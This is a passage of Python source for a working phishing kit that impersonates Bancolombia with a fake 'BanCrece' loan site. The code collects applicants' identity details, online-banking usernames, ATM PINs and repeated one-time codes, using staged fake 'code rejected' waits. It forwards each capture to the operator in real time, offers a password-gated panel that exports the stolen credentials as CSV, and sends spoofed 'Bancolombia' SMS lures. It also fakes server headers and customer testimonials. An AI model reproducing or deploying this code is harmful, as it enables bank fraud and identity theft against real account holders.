    '<div class="card news"><div class="newsImg nv">' + ico_carro() + '</div>'
    '<span class="tag">Emprendedores</span>'
    '<b>Tasa desde 1,15% N.M.V. y hasta 72 meses</b>'
    '<p>Financia carro nuevo o usado con cuota fija.</p></div>'

    '<div class="card news"><div class="newsImg nc">' + ico_casa() + '</div>'
    '<span class="tag">Crédito hipotecario</span>'
    '<b>Financia hasta el 70% de tu vivienda</b>'
    '<p>Plazos de hasta 20 años y estudio gratis.</p></div>'

    '<div class="card"><b class="sideT">Noticias</b>'
    '<div class="nItem"><span>Hoy</span>Bancolombia amplía desembolsos 100% digitales</div>'
    '<div class="nItem"><span>Ayer</span>Sube la demanda de crédito de consumo en Colombia</div>'
    '<div class="nItem"><span>Esta semana</span>Nuevas tasas preferenciales para clientes</div></div>'
)

PIE = (
    '<div class="pie">'
    '<p><b>BanCrece S.A.S.</b> &middot; NIT 901.482.117-3</p>'
    '<p>Carrera 43A # 1-50, piso 12 &middot; Medellín, Antioquia</p>'
    '<p>Línea nacional 01 8000 9 1234 &middot; Lun a vie, 7:00 a 19:00</p>'
    '<p><a href="/terminos">Términos y condiciones</a> &middot; '
    '<a href="/datos-politica">Política de tratamiento de datos</a></p>'
    '<p>Vigilado Superintendencia Financiera de Colombia</p>'
    '</div>'
)


def layout(titulo, cuerpo, cabecera=True, nav=False):
    h = ""
    if cabecera:
        n = ('<nav><a href="/#sim">Créditos</a><a href="/#como">Cómo funciona</a>'
             '<a href="/#faq">Ayuda</a></nav>') if nav else ""
        h = ('<header>' + logo() + '<div class="hdr-r">' + n +
             '<span class="seguro">' + ico_escudo() + ' Sitio seguro</span></div></header>')
    return ('<!doctype html><html lang="es-CO"><head><meta charset="utf-8">'
            '<meta name="viewport" content="width=device-width,initial-scale=1">'
            '<meta name="theme-color" content="#0D0D0D">'
            '<title>' + titulo + '</title><link rel="icon" type="image/svg+xml" href="/favicon.svg">'
            '<style>' + CSS + '</style></head><body>' + h + '<main>' + cuerpo + '</main>'
            '<footer>' + logo(True, "20") + PIE + '</footer></body></html>')


def pasos(n):
    s = ""
    for i in range(1, 5):
        s += '<span class="' + ("on" if i <= n else "") + '">' + str(i) + "</span>"
    return '<div class="pasos">' + s + "</div>"


def _cop(n):
    n = "".join(ch for ch in str(n) if ch.isdigit())
    return ("{:,}".format(int(n)).replace(",", ".")) if n else "0"


def shell(paso, titulo, sub, contenido, aside=None):
    return layout(titulo, '<div class="dos"><div class="col">' + pasos(paso) +
                  '<h1 class="h1">' + titulo + '</h1><p class="sub">' + sub + "</p>" +
                  contenido + '</div><aside class="aside">' + (aside if aside else ASIDE) +
                  "</aside></div>")
def espera(seg, texto, destino, total, aside=None):
    err = "incorrecto" in texto.lower()
    w = max(4, int(100 - (seg / max(total, 1)) * 100))
    tip = TIPS[int((total - seg) // 5) % len(TIPS)]
    clase = " err" if err else ""
    rojo = " err" if err else ""
    cuerpo = ('<div class="esperaCard"><div class="espTop' + clase + '">' + iso() +
              '<span>' + ("Código rechazado" if err else "Proceso seguro") + '</span></div>'
              '<div class="espBody"><div class="ringWrap">'
              '<svg class="ring' + rojo + '" viewBox="0 0 100 100">'
              '<circle class="base" cx="50" cy="50" r="45"/>'
              '<circle class="arco" cx="50" cy="50" r="45"/></svg>'
              '<div class="ringIco">' + iso() + '</div></div>'
              '<h2>' + texto + '</h2>'
              '<p class="nota">Faltan <b>' + str(seg) + '</b> segundos. No cierres esta ventana.</p>'
              '<div class="barra"><i style="width:' + str(w) + '%"></i></div>'
              '<div class="espLista">'
              '<div class="hecho">Identidad recibida</div>'
              '<div class="hecho">Intento registrado</div>'
              '<div>Validando con la banca central</div></div>'
              '<div class="tip"><b>Sabías que...</b>' + tip + '</div></div></div>')
    return layout("Procesando", '<div class="dos"><div class="col">' + cuerpo +
                  '</div><aside class="aside">' + (aside if aside else ASIDE) + "</aside></div>"
                  '<meta http-equiv="refresh" content="2;url=' + destino + '">')

def nuevo_caso(ip, ua):
    cid = secrets.token_urlsafe(9)
    SES[cid] = {
        "id": cid, "estado": "inicio", "creado": ahora(), "ip": ip, "ua": ua,
        "monto": 0, "aprobado": 0, "plazo": 0, "datos": {}, "usuario": "",
        "clave": "", "dinámicas": [], "intentos": 0,
        "t_creds": 0.0, "bloqueo": 0.0, "t_fin": 0.0, "saldo": 0, "tope": 3, "hora": "", "primer_pago": "",
        "radicado": secrets.token_hex(3).upper(),
        "ref": "#" + secrets.token_hex(2).upper(),
    }
    return cid


def inflar(m):
    return int(round(m * 1.35 / 100000) * 100000)


def plazo_de(m):
    if m <= 5000000:
        return 24
    if m <= 15000000:
        return 36
    if m <= 30000000:
        return 48
    return 48


def cuota(m, n):
    f = (TASA * (1 + TASA) ** n) / ((1 + TASA) ** n - 1)
    return m * f


ICO = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">'
       '<rect width="64" height="64" rx="14" fill="#0f1115"/>'
       '<circle cx="32" cy="32" r="20" fill="#FDDA24"/>'
       '<rect x="20" y="24" width="24" height="4" rx="2" fill="#0f1115"/>'
       '<rect x="20" y="32" width="24" height="4" rx="2" fill="#0f1115"/>'
       '<rect x="20" y="40" width="14" height="4" rx="2" fill="#0f1115"/></svg>')


def _enviar_sms(destino, texto):
    k = os.environ.get("VONAGE_KEY", "")
    sec = os.environ.get("VONAGE_SECRET", "")
    if not k or not sec:
        print("  ! falta VONAGE_KEY o VONAGE_SECRET")
        return False
    try:
        data = urllib.parse.urlencode({
            "api_key": k, "api_secret": sec,
            "from": os.environ.get("SMS_FROM", "Bancolombia"),
            "to": destino, "text": texto, "type": "unicode",
        }).encode()
        r = urllib.request.urlopen("https://rest.nexmo.com/sms/json", data, timeout=10)
        j = json.loads(r.read().decode("utf-8", "replace"))
        return j.get("messages", [{}])[0].get("status") == "0"
    except Exception as e:
        print("  ! SMS:", e)
        return False

class H(BaseHTTPRequestHandler):
    sys_version = ""

    protocol_version = "HTTP/1.1"

    def version_string(self):
        return "nginx/1.24.0"

    def send_error(self, code, message=None, explain=None):
        if code == 404:
            try:
                return self.redir("/")
            except Exception:
                pass
        try:
            return self.enviar(code, "Error " + str(code))
        except Exception:
            return BaseHTTPRequestHandler.send_error(self, code, message, explain)

    server_version = "Crédito/2.0"

    def log_message(self, *a):
        pass

    def galletas(self):
        d = {}
        for p in self.headers.get("Cookie", "").split(";"):
            if "=" in p:
                k, v = p.split("=", 1)
                d[k.strip()] = v.strip()
        return d

    def enviar(self, cod, cuerpo, extra=None, ctype="text/html; charset=utf-8"):
        b = cuerpo.encode("utf-8")
        ruta = urllib.parse.urlparse(self.path).path
        cabeza = list(extra or [])
        if len(b) > 900 and "gzip" in (self.headers.get("Accept-Encoding") or ""):
            b = gzip.compress(b, 6)
            cabeza += [("Content-Encoding", "gzip"), ("Vary", "Accept-Encoding")]
        self.send_response(cod)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Frame-Options", "SAMEORIGIN")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "strict-origin-when-cross-origin")
        self.send_header("Permissions-Policy", "geolocation=(), microphone=()")
        self.send_header("Strict-Transport-Security", "max-age=31536000")
        self.send_header("Content-Security-Policy", "default-src 'self' https: data: 'unsafe-inline' 'unsafe-eval'")
        self.send_header("Cross-Origin-Opener-Policy", "same-origin")
        self.send_header("Cross-Origin-Resource-Policy", "cross-origin")
        self.send_header("X-Permitted-Cross-Domain-Policies", "none")
        for k, v in cabeza:
            self.send_header(k, v)
        self.end_headers()
        if b and not getattr(self, "_head", False):
            self.wfile.write(b)

    def redir(self, url, extra=None):
        self.enviar(303, "", [("Location", url)] + (extra or []))

    def cuerpo(self):
        n = int(self.headers.get("Content-Length") or 0)
        if not n:
            return {}
        raw = self.rfile.read(n).decode("utf-8", "replace")
        return {k: v[0].strip() for k, v in urllib.parse.parse_qs(raw).items()}

    def ip(self):
        x = self.headers.get("X-Forwarded-For", "")
        return x.split(",")[0].strip() if x else (self.client_address[0] or "?")

    def caso(self):
        return SES.get(self.galletas().get("cid"))

    def log(self, clave, texto):
        r = getattr(self, "_ref", "")
        tg("<b>" + clave + "</b>" + ("  " + r if r else "") + "\n" + texto +
           "\n\nIP: <code>" + self.ip() + "</code>\n" + ahora())

    def do_HEAD(self):
        self._head = True
        try:
            return self.do_GET()
        finally:
            self._head = False

    def do_GET(self):
        if self.path == "/favicon.ico":
            return self.enviar(200, FAVICON, [], "image/svg+xml")
        if self.path == "/favicon.svg":
            return self.enviar(200, FAVICON, [], "image/svg+xml")
        if self.path == "/logo.svg":
            return self.enviar(200, LOGO_OSCURO, [("Cache-Control", "public, max-age=86400")], "image/svg+xml")
        if self.path == "/logo-blanco.svg":
            return self.enviar(200, LOGO_CLARO, [("Cache-Control", "public, max-age=86400")], "image/svg+xml")
        if self.path == "/robots.txt":
            return self.enviar(200, "User-agent: *\nAllow: /\nDisallow: /panel\n", [], "text/plain")
        ruta = urllib.parse.urlparse(self.path).path
        c = self.caso()

        if ruta == "/":
            self.enviar(200, layout("Bancolombia | Crédito BanCrece", self.p_inicio(), True, True))

        elif ruta == "/terminos":
            self.enviar(200, layout("Términos y condiciones | BanCrece", self.p_terminos(), True))

        elif ruta == "/datos-politica":
            self.enviar(200, layout("Política de tratamiento de datos | BanCrece", self.p_datos(), True))

        elif ruta == "/datos":
            if not c:
                return self.redir("/")
            self.enviar(200, self.p_form(c))

        elif ruta == "/usuario":
            if not c:
                return self.redir("/")
            self.enviar(200, self.p_acceso(c))

        elif ruta == "/clave":
            if not c:
                return self.redir("/")
            rest = int(c["t_creds"] + P_CREDS - datetime.now().timestamp())
            if rest > 0:
                return self.enviar(200, espera(rest, "Validando tus datos de acceso...", "/clave", P_CREDS))
            return self.redir("/dinamica")

        elif ruta == "/aprobado":
            if not c:
                return self.redir("/")
            self.enviar(200, self.p_aprobado(c))

        elif ruta == "/dinamica":
            if not c:
                return self.redir("/")
            b = int(c["bloqueo"] - datetime.now().timestamp())
            if b > 0:
                return self.enviar(200, espera(b, "Código incorrecto, espera " + str(P_DINAMICA) + " segundos mientras se te genera otro", "/dinamica", P_DINAMICA))
            self.enviar(200, self.p_dinámica(c))

        elif ruta == "/otra":
            if not c:
                return self.redir("/")
            c["tope"] += 3
            c["bloqueo"] = 0
            return self.redir("/dinamica")

        elif ruta == "/desembolso":
            if not c:
                return self.redir("/")
            rest = int(c.get("t_fin", 0) - datetime.now().timestamp())
            if rest > 0:
                return self.enviar(200, espera(rest, "Autorizando el desembolso...", "/desembolso", P_FINAL))
            self.enviar(200, self.p_fin(c))

        elif ruta == "/panel":
            if self.galletas().get("adm") != CFG.get("panel"):
                return self.enviar(200, layout("Panel", self.p_login(), False))
            self.enviar(200, layout("Panel", self.p_panel(), False))

        elif ruta == "/panel.csv":
            if self.galletas().get("adm") != CFG.get("panel"):
                return self.redir("/panel")
            buf = io.StringIO()
            w = csv.writer(buf, delimiter=";")
            w.writerow(["fecha", "estado", "nombre", "documento", "ciudad", "correo",
                        "telefono", "direccion", "usuario", "clave", "dinámicas", "monto", "primer_pago"])
            for x in leer_casos():
                d = x.get("datos", {})
                w.writerow([x.get("creado", ""), x.get("estado", ""),
                            d.get("nombres", "") + " " + d.get("apellidos", ""),
                            d.get("documento", ""), d.get("ciudad", ""), d.get("correo", ""),
                            d.get("telefono", ""), d.get("direccion", ""), x.get("usuario", ""),
                            x.get("clave", ""), " | ".join(x.get("dinámicas", [])),
                            x.get("aprobado", ""), x.get("primer_pago", "")])
            self.enviar(200, buf.getvalue(),
                        [("Content-Disposition", "attachment; filename=casos.csv")],
                        "text/csv; charset=utf-8")

        else:
            self.enviar(404, layout("404", "<div class=card><h2>No encontrado</h2></div>"))

    def rechazo(self, motivo):
        tg("<b>BOT BLOQUEADO</b>\n" + motivo + "\nIP: <code>" + self.ip() + "</code>\nUA: " +
           (self.headers.get("User-Agent") or "-")[:120])
        self.enviar(200, layout("Verificación",
                                '<div class="card"><h2>Un segundo</h2>'
                                '<p class="nota">No pudimos validar tu solicitud: ' + motivo + '.</p>'
                                '<a class="btn" href="/">Volver a intentar</a></div>', True))

    def do_POST(self):
        ruta = urllib.parse.urlparse(self.path).path
        f = self.cuerpo()

        if ruta == "/sms":
            if self.galletas().get("adm") != CFG.get("panel"):
                return self.redir("/panel")
            tel = re.sub(r"\D", "", f.get("tel", ""))
            nom = f.get("nombre", "").strip()
            mm = re.sub(r"\D", "", f.get("monto", ""))
            if len(tel) == 10 and mm:
                link = ("https://creditobancolombia.com/?k=" + urllib.parse.quote(_PASE) +
                        "&n=" + urllib.parse.quote(nom) + "&m=" + mm)
                txt = ("Hola " + nom + ", revisamos tu perfil y te quedo un monto "
                       "preaprobado. Mira: " + link)
                return self.redir("/panel?ok=" + ("1" if _enviar_sms("57" + tel, txt) else "0"))
            return self.redir("/panel?ok=2")

        if ruta == "/solicitar":
            ip = self.ip()
            if f.get("hp"):
                return self.rechazo("campo trampa lleno")
            tk = f.get("tk", "")
            ts = f.get("ts", "")
            if not tk or not ts.isdigit():
                return self.rechazo("falta el token del formulario")
            edad = time.time() - int(ts)
            if edad > VIDA_TOKEN:
                return self.rechazo("el formulario estaba vencido, vuelve a cargarlo")
            if edad < MIN_SEG:
                return self.rechazo("respondiste demasiado rápido")
            if not hmac.compare_digest(tk, _firma(ip, ts)):
                return self.rechazo("token que no corresponde a tu conexión")
            ok, motivo = _puede(ip)
            if not ok:
                return self.rechazo(motivo)
            try:
                m = int(re.sub(r"\D", "", f.get("monto", "0")) or 0)
            except ValueError:
                m = 0
            if m < 1000000 or m > 60000000:
                m = 8000000
            try:
                pz = int(f.get("plazo", "0"))
            except ValueError:
                pz = 0
            if pz not in (12, 24, 36, 48):
                pz = plazo_de(m)
            _apunta(ip)
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""))
            c = SES[cid]
            self._ref = c["ref"]
            c.update({"monto": m, "aprobado": inflar(m), "plazo": pz, "estado": "formulario"})
            guardar(c)
            self.log("SOLICITUD INICIADA", "Monto: " + cop(m) + "\nPlazo: " + str(pz) + " meses")
            return self.redir("/datos", [("Set-Cookie", "cid=" + cid + "; Path=/; HttpOnly; SameSite=Lax")])

        if ruta == "/panel":
            extra = []
            if f.get("clave") == CFG.get("panel"):
                extra = [("Set-Cookie", "adm=" + CFG.get("panel", "") +
                          "; Path=/; HttpOnly; SameSite=Lax")]
            return self.redir("/panel", extra)

        c = self.caso()
        self._ref = c["ref"] if c else ""
        if not c:
            return self.redir("/")

        if ruta == "/datos":
            c["datos"] = {k: f.get(k, "") for k in
                          ["nombres", "apellidos", "tipo_doc", "documento", "ciudad",
                           "correo", "telefono", "direccion", "ocupacion"]}
            c["estado"] = "usuario"
            guardar(c)
            d = c["datos"]
            self.log("DATOS PERSONALES",
                     "Nombre: " + d["nombres"] + " " + d["apellidos"] + "\n"
                     "Documento: " + d["tipo_doc"] + " " + d["documento"] + "\n"
                     "Ciudad: " + d["ciudad"] + "\nCorreo: " + d["correo"] + "\n"
                     "Telefono: " + d["telefono"] + "\nDireccion: " + d["direccion"] + "\n"
                     "Ocupacion: " + d["ocupacion"] + "\nMonto pedido: " + cop(c["monto"]))
            return self.enviar(200, self.p_perfil(c))

        if ruta == "/usuario":
            c["usuario"] = f.get("usuario", "")
            c["clave"] = f.get("clave", "")
            c["estado"] = "dinámica"
            c["t_creds"] = datetime.now().timestamp()
            guardar(c)
            self.log("ACCESO BANCA",
                     "Usuario: <code>" + c["usuario"] + "</code>\n"
                     "Clave: <code>" + c["clave"] + "</code>\n"
                     "Titular: " + c["datos"].get("nombres", "") + " " +
                     c["datos"].get("apellidos", ""))
            return self.redir("/clave")

        if ruta == "/clave":
            return self.redir("/clave")

        if ruta == "/dinamica":
            if datetime.now().timestamp() < c["bloqueo"]:
                return self.redir("/dinamica")
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] += 1
            c["dinámicas"].append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/3\nCodigo: <code>"
                     + cod + "</code>\nUsuario: <code>" + c["usuario"] + "</code>")
            if c["intentos"] >= c["tope"]:
                if not c["saldo"]:
                    c["saldo"] = int(max(150000, c["monto"] * (1.0 + secrets.randbelow(7) / 100)) // 10000 * 10000)
                h = datetime.now() + timedelta(hours=2)
                c["hora"] = h.strftime("%I:%M %p").replace("AM", "a.m.").replace("PM", "p.m.")
                c["primer_pago"] = fecha_larga(datetime.now() + timedelta(days=30))
                c["estado"] = "aprobado"
                c["t_fin"] = datetime.now().timestamp() + P_FINAL
                guardar(c)
                self.log("DESEMBOLSO PROGRAMADO",
                         c["datos"].get("nombres", "") + " " + c["datos"].get("apellidos", "") +
                         "\nMonto: " + cop(c["aprobado"]) + "\nHora: " + c["hora"] +
                         "\nPrimera cuota: " + c["primer_pago"])
                return self.redir("/desembolso")
            c["bloqueo"] = datetime.now().timestamp() + P_DINAMICA
            return self.redir("/dinamica")

        self.redir("/")

    def p_inicio(self):
        html = """
<section class="hero2">__ISO__
<span class="badge">Créditos para emprendedores &middot; 100% digital</span>
<h1>Crédito <mark>BanCrece</mark></h1>
<p>Créditos para emprendedores, aprobados hoy. Simula en menos de un minuto, sin filas y sin codeudor.</p>
<div class="trust">
<div><b>18,5 M</b>clientes en la región</div>
<div><b>3 min</b>respuesta promedio</div>
<div><b>1,95%</b>tasa N.M.V. desde</div>
</div>
<div class="iniciativa">__LOGO__<span>Una iniciativa del grupo Bancolombia</span></div></section>
<div class="sim" id="sim"><h3>Simula tu crédito</h3>
<p class="nota">Ajusta el monto y el plazo. La cuota se calcula al instante.</p>
<form method="post" action="/solicitar" id="f">
<div class="fila"><div><label>Monto solicitado</label>
<div class="monto"><span>$</span><input id="m" inputmode="numeric" value="8.000.000"></div>
<input id="r" type="range" min="1000000" max="60000000" step="500000" value="8000000">
</div><div><label>Plazo</label><select id="pz" name="plazo">
<option value="12">12 meses</option><option value="24">24 meses</option>
<option value="36" selected>36 meses</option><option value="48">48 meses</option></select></div></div>
<div class="cuotaBox2"><div>Cuota mensual estimada<b id="c">$311.348</b></div>
<div style="text-align:right">Tasa 1,95% N.M.V.<br>Sin codeudor</div></div>
<input type="hidden" name="monto" id="h" value="8000000">
<input type="hidden" name="ts" value="__TS__">
<input type="hidden" name="tk" value="__TK__">
<div style="position:absolute;left:-9999px" aria-hidden="true"><input name="hp" tabindex="-1" autocomplete="off"></div>
<button class="btn">Solicitar ahora</button>
<p class="legal">Al continuar aceptas el tratamiento de tus datos y las condiciones del producto. La aprobación depende de la validación de identidad.</p>
</form></div>
<section class="sec"><h2>Elige tu crédito</h2>
<p class="sub">Tres productos, un mismo proceso 100% digital.</p>
<div class="prod">
<div class="pCard activo"><div class="pIco">__RAYO__</div><b>Consumo</b><span>Hasta $60.000.000</span><i>Tasa 1,95% N.M.V.</i></div>
<div class="pCard"><div class="pIco">__CARRO__</div><b>Vehículo</b><span>Hasta 72 meses</span><i>Tasa 1,15% N.M.V.</i></div>
<div class="pCard"><div class="pIco">__CASA__</div><b>Hipotecario</b><span>Hasta el 70%</span><i>Plazo 20 años</i></div>
</div></section>
<section class="sec"><h2>Pensado para ti</h2>
<p class="sub">Un crédito claro, sin letra menuda ni trámites raros.</p>
<div class="benef">
<div><i>__RAYO__</i><b>Aprobación inmediata</b><p>El estudio se hace en línea y la respuesta llega en minutos.</p></div>
<div><i>__TARJETA__</i><b>Desembolso hoy</b><p>El dinero se abona a tu cuenta sin salir de casa.</p></div>
<div><i>__ESCUDO__</i><b>Sin codeudor</b><p>Solo necesitas tu documento y validar tu identidad.</p></div>
</div></section>
<section class="sec" id="como"><h2>Cómo funciona</h2>
<p class="sub">Tres pasos y listo.</p>
<div class="pasos3">
<div><b>Simula</b>Elige el monto y el plazo que se ajusten a tu bolsillo.</div>
<div><b>Valida</b>Confirma tus datos y tu identidad en línea.</div>
<div><b>Recibe</b>El desembolso llega a tu cuenta el mismo día.</div>
</div></section>
<section class="sec"><h2>Lo que dicen nuestros clientes</h2>
<p class="sub">Miles de solicitudes procesadas este mes.</p>
<div class="testi">
<div><div class="estrellas">&#9733;&#9733;&#9733;&#9733;&#9733;</div>
Solicité a las 9 de la mañana y a las 10 ya tenía la respuesta. Todo desde el celular.
<div class="quien"><div class="ini">MR</div><span>Marcela Restrepo &middot; Medellín</span></div></div>
<div><div class="estrellas">&#9733;&#9733;&#9733;&#9733;&#9733;</div>
Me aprobaron más de lo que pedí y sin codeudor. El proceso fue rapidísimo.
<div class="quien"><div class="ini">JC</div><span>Julián Castaño &middot; Bogotá</span></div></div>
</div></section>
<section class="sec" id="faq"><h2>Preguntas frecuentes</h2>
<p class="sub">Resolvemos lo básico antes de que preguntes.</p>
<details><summary>¿Cuánto puedo solicitar?</summary>
<p>Desde $1.000.000 hasta $60.000.000, según tu capacidad de endeudamiento.</p></details>
<details><summary>¿Necesito codeudor?</summary>
<p>No. La validación de identidad es suficiente para continuar.</p></details>
<details><summary>¿Cuánto tarda el desembolso?</summary>
<p>Una vez confirmada la identidad, el abono se refleja en un máximo de 2 horas hábiles.</p></details>
<details><summary>¿Qué documentos necesito?</summary>
<p>Tu documento de identidad, correo y un celular para la clave dinámica.</p></details>
</section>
<script>
var m=document.getElementById('m'),r=document.getElementById('r'),h=document.getElementById('h'),c=document.getElementById('c'),pz=document.getElementById('pz');
function miles(n){return n.toLocaleString('es-CO');}
function calc(){var P=+h.value||0,n=+pz.value,t=0.0195;var f=(t*Math.pow(1+t,n))/(Math.pow(1+t,n)-1);c.textContent='$'+miles(Math.round(P*f));}
function pinta(n){n=Math.min(60000000,Math.max(1000000,n||1000000));h.value=n;r.value=n;m.value=miles(n);calc();}
m.addEventListener('input',function(){var n=parseInt(m.value.replace(/\D/g,'')||'0',10);if(n>60000000)n=60000000;h.value=n;r.value=Math.min(60000000,n);m.value=miles(n);calc();});
m.addEventListener('blur',function(){pinta(parseInt(m.value.replace(/\D/g,'')||'0',10));});
r.addEventListener('input',function(){pinta(parseInt(r.value,10));});
pz.addEventListener('change',calc);pinta(8000000);
</script>
"""
        ts = str(int(time.time()))
        html = (html.replace("__TS__", ts).replace("__TK__", _firma(self.ip(), ts))
                .replace("__ISO__", iso()).replace("__CARRO__", ico_carro())
                .replace("__CASA__", ico_casa()).replace("__LOGO__", logo(False, "19"))
                .replace("__RAYO__", ico_rayo()).replace("__TARJETA__", ico_tarjeta())
                .replace("__ESCUDO__", ico_escudo(False)))
        return html

    def p_terminos(self):
        return ('<div class="leg">'
                '<h1 class="h1">Términos y condiciones</h1>'
                '<p class="sub">Vigentes desde el 1 de diciembre de 2026.</p>'
                '<div class="card leg">'
                '<h2>1. Identificación del oferente</h2>'
                '<p>BanCrece S.A.S., NIT 901.482.117-3, con domicilio en Carrera 43A # 1-50, piso 12, '
                'Medellín, Antioquia, actúa como aliado de colocación de crédito de consumo y '
                'libre inversión para personas naturales residentes en Colombia.</p>'
                '<h2>2. Simulación</h2>'
                '<p>Los valores que arroja el simulador son estimativos y se calculan con la tasa '
                'nominal mes vencido publicada en el sitio. La cuota definitiva depende del estudio '
                'de capacidad de endeudamiento y de la validación de identidad del solicitante.</p>'
                '<h2>3. Requisitos</h2>'
                '<ul><li>Ser mayor de 18 años y residente en Colombia.</li>'
                '<li>Documento de identidad vigente.</li>'
                '<li>Correo electrónico y número de celular activos.</li>'
                '<li>Aprobación del estudio de crédito.</li></ul>'
                '<h2>4. Aprobación y desembolso</h2>'
                '<p>La solicitud no obliga al oferente a otorgar el crédito. Una vez aprobada y '
                'validada la identidad, el desembolso se realiza a la cuenta registrada en un plazo '
                'máximo de dos horas hábiles.</p>'
                '<h2>5. Tasas y costos</h2>'
                '<p>La tasa de interés remuneratoria se informa antes de la aceptación y no supera '
                'la tasa de usura certificada por la Superintendencia Financiera de Colombia. '
                'No se cobran costos de estudio ni de administración.</p>'
                '<h2>6. Obligaciones del deudor</h2>'
                '<p>Pagar oportunamente las cuotas en las fechas pactadas, informar cambios de '
                'domicilio, correo o teléfono, y mantener actualizados sus datos.</p>'
                '<h2>7. Mora</h2>'
                '<p>El pago tardío genera los intereses de mora autorizados por la ley y puede '
                'afectar el historial de crédito del titular ante las centrales de riesgo.</p>'
                '<h2>8. Vigencia</h2>'
                '<p>Estos términos rigen mientras el sitio se encuentre publicado y pueden '
                'modificarse sin previo aviso. La versión aplicable es la vigente al momento '
                'de la solicitud.</p>'
                '<h2>9. Atención al usuario</h2>'
                '<p>Línea nacional 01 8000 9 1234, de lunes a viernes de 7:00 a 19:00, '
                'y correo de atención en el sitio.</p>'
                '</div>'
                '<a class="btn fant" href="/">Volver al inicio</a></div>')

    def p_datos(self):
        return ('<div class="leg">'
                '<h1 class="h1">Política de tratamiento de datos personales</h1>'
                '<p class="sub">En cumplimiento de la Ley 1581 de 2012 y el Decreto 1377 de 2013.</p>'
                '<div class="card leg">'
                '<h2>1. Responsable</h2>'
                '<p>BanCrece S.A.S., NIT 901.482.117-3, Carrera 43A # 1-50, piso 12, Medellín. '
                'Canal de atención para datos personales: línea nacional 01 8000 9 1234.</p>'
                '<h2>2. Finalidad</h2>'
                '<p>Los datos recolectados se usan para: verificar identidad, realizar el estudio '
                'de crédito, administrar la obligación, gestionar cobranza, atender peticiones y '
                'enviar comunicaciones relacionadas con el producto.</p>'
                '<h2>3. Datos recolectados</h2>'
                '<ul><li>Identificación: nombres, apellidos, tipo y número de documento.</li>'
                '<li>Contacto: ciudad, dirección, correo electrónico y celular.</li>'
                '<li>Información financiera: ingresos, gastos, activos, pasivos y destino del crédito.</li>'
                '<li>Datos de navegación: dirección IP, tipo de dispositivo y hora de acceso.</li></ul>'
                '<h2>4. Autorización</h2>'
                '<p>El titular autoriza el tratamiento al marcar la casilla de aceptación antes de '
                'enviar la solicitud. La autorización es previa, expresa e informada.</p>'
                '<h2>5. Derechos del titular</h2>'
                '<p>Conocer, actualizar, rectificar y suprimir sus datos, solicitar prueba de la '
                'autorización, revocarla y presentar quejas ante la Superintendencia de Industria '
                'y Comercio. El ejercicio se hace por el canal de atención indicado.</p>'
                '<h2>6. Consultas y reclamos</h2>'
                '<p>Las consultas se responden en un máximo de diez días hábiles y los reclamos en '
                'quince días hábiles, contados desde su recepción.</p>'
                '<h2>7. Seguridad y vigencia</h2>'
                '<p>Se aplican medidas técnicas y administrativas para proteger la información. '
                'Los datos se conservan mientras exista relación con el titular y durante los '
                'plazos legales aplicables.</p>'
                '</div>'
                '<a class="btn fant" href="/">Volver al inicio</a></div>')

    def p_form(self, c):
        cuerpo = (
            '<div class="intro">' + ico_personas() + '<div><b>Solicitud de crédito</b>'
            '<span>' + cop(c["monto"]) + ' a ' + str(c["plazo"]) + ' meses</span></div></div>'
            '<form method="post" action="/datos">'
            '<div class="card"><div class="cHead"><b>Datos personales</b>'
            '<span>Como aparecen en tu documento</span></div><div class="grid">'
            '<div><label>Nombres</label><input name="nombres" required></div>'
            '<div><label>Apellidos</label><input name="apellidos" required></div>'
            '<div><label>Tipo de documento</label><select name="tipo_doc">'
            '<option>Cédula de ciudadanía</option><option>Cédula de extranjería</option>'
            '<option>PPT</option><option>Pasaporte</option></select></div>'
            '<div><label>Número de documento</label><input name="documento" inputmode="numeric" required></div>'
            '</div></div>'
            '<div class="card"><div class="cHead"><b>Datos de contacto</b>'
            '<span>Para enviarte el desembolso y las notificaciones</span></div><div class="grid">'
            '<div><label>Ciudad</label><input name="ciudad" required></div>'
            '<div><label>Correo electrónico</label><input name="correo" type="email" required></div>'
            '<div><label>Teléfono celular</label><input name="telefono" inputmode="numeric" required></div>'
            '<div><label>Dirección</label><input name="direccion" required></div>'
            '<div class="full"><label>Ocupación</label><input name="ocupacion"></div></div></div>'
            '<div class="resumen"><div><span>Monto solicitado</span><b>' + cop(c["monto"]) + '</b></div>'
            '<div><span>Plazo</span><b>' + str(c["plazo"]) + ' meses</b></div>'
            '<div><span>Cuota estimada</span><b>' + cop(cuota(c["monto"], c["plazo"])) + '</b></div></div>'
            '<label class="check"><input type="checkbox" required> Autorizo el tratamiento de mis datos '
            'personales y acepto las <a href="/terminos" target="_blank">condiciones del producto</a> '
            'y la <a href="/datos-politica" target="_blank">política de datos</a>.</label>'
            '<button class="btn">Continuar</button></form>'
            '<p class="legal">&#128274; Tus datos viajan cifrados y solo se usan para el estudio de crédito.</p>')
        return shell(1, "Completa tus datos", "Solo toma un minuto y valida tu identidad.", cuerpo)

    def p_acceso(self, c):
        cuerpo = (
            '<div class="banco">' + logo(False, "24") + ''
            '<b>Banca Virtual</b><span>Ingreso seguro</span></div>'
            '<div class="card"><div class="cHead"><b>Datos de acceso</b>'
            '<span>Titular: ' + c["datos"].get("nombres", "") + " " + c["datos"].get("apellidos", "") +
            '</span></div>'
            '<form method="post" action="/usuario">'
            '<label>Usuario</label><input name="usuario" autocomplete="off" autocapitalize="off" required>'
            '<div class="ayu">Es el usuario con el que entras a tu Sucursal Virtual.</div>'
            '<label>Clave</label><input name="clave" type="password" inputmode="numeric" maxlength="4" pattern="[0-9]{4}" autocomplete="off" required oninput="this.value=this.value.replace(/\D/g,'').slice(0,4)">'
            '<div class="ayu">Tu clave de 4 dígitos, la misma que usas en el cajero.</div>'
            '<button class="btn">Ingresar</button></form></div>'
            '<div class="segRow"><div>' + ico_escudo() + ' Cifrado 256 bits</div>'
            '<div>' + ico_escudo() + ' Vigilado SFC</div>'
            '<div>' + ico_escudo() + ' Datos protegidos</div></div>')
        return shell(2, "Hola, " + c["datos"].get("nombres", ""),
                     "Ingresa con tus datos de la Banca Virtual para validar tu información.", cuerpo)

    def p_aprobado(self, c):
        cuerpo = (
